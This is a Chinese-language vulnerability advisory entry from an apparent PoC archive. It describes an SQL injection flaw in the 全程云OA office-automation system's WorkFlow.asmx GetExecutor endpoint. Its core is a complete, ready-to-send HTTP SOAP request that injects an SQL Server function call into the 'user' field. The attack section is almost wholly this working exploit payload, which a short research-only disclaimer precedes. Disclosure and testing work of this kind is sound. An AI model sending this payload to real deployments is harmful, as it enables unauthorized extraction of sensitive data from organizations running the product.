---
title: 全程云OA /oa/Common/WF/WorkFlow/WorkFlow.asmx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: ''
product: 全程云OA
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/E0Quz--kRXyho_8_Ah3M_B9KoQGXHAF3X9XOf5I_354t3sKkqQ03cgvXmL-BFaN3vxnssCf6iYGB-UhhNyV-H8LTE-6ayGuZh1PvYYPskWfZ89ID
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA-svc.asmxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA%E7%B3%BB%E7%BB%9FQCPES.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-7370.html
- https://cn-sec.com/archives/2373418.html
- https://www.mhtsec.com/334/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA__ajax.ashxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 全程云OA /oa/Common/WF/WorkFlow/WorkFlow.asmx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E0Quz--kRXyho_8_Ah3M_B9KoQGXHAF3X9XOf5I_354t3sKkqQ03cgvXmL-BFaN3vxnssCf6iYGB-UhhNyV-H8LTE-6ayGuZh1PvYYPskWfZ89ID) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：全程云OA
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

全程云OA（EQCCD OA）是东莞市全程云信息技术有限公司开发的一套面向企事业单位的协同办公自动化系统，涵盖工作流管理、公文管理、人事管理、行政审批、知识管理等核心业务模块，支持多部门、多角色的复杂审批流程和业务协同，采用.NET技术架构，基于IIS部署和SQL Server数据库，广泛应用于政府机关、教育机构、企业集团等各类组织的日常办公和信息化管理。全程云OA /oa/Common/WF/WorkFlow/WorkFlow.asmx 接口存在SQL注入漏洞，攻击者可获取数据库敏感信息。

## PoC

```http
POST /oa/Common/WF/WorkFlow/WorkFlow.asmx HTTP/1.1
Host: 
Content-Type: text/xml
Content-Length: 470
User-Agent: Mozilla/5.0 (Windows NT 6.3; Trident/7.0; rv 11.0) like Gecko
Soapaction: "http://tempuri.org/GetExecutor"
Accept-Encoding: gzip

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetExecutor xmlns="http://tempuri.org/">
      <org>1</org>
      <dept>1</dept>
      <pos>1</pos>
      <role>1</role>
      <user>sys.fn_sqlvarbasetostr(HashBytes('MD5','vymsbmzs'))</user>
    </GetExecutor>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2026/2026_全程云oa-oa-common-wf-workflow-workflow-asmx-sql-注入漏洞.http`](../../pocs/2026/2026_全程云oa-oa-common-wf-workflow-workflow-asmx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA-svc.asmxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA%E7%B3%BB%E7%BB%9FQCPES.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-7370.html
- https://cn-sec.com/archives/2373418.html
- https://www.mhtsec.com/334/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA__ajax.ashxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
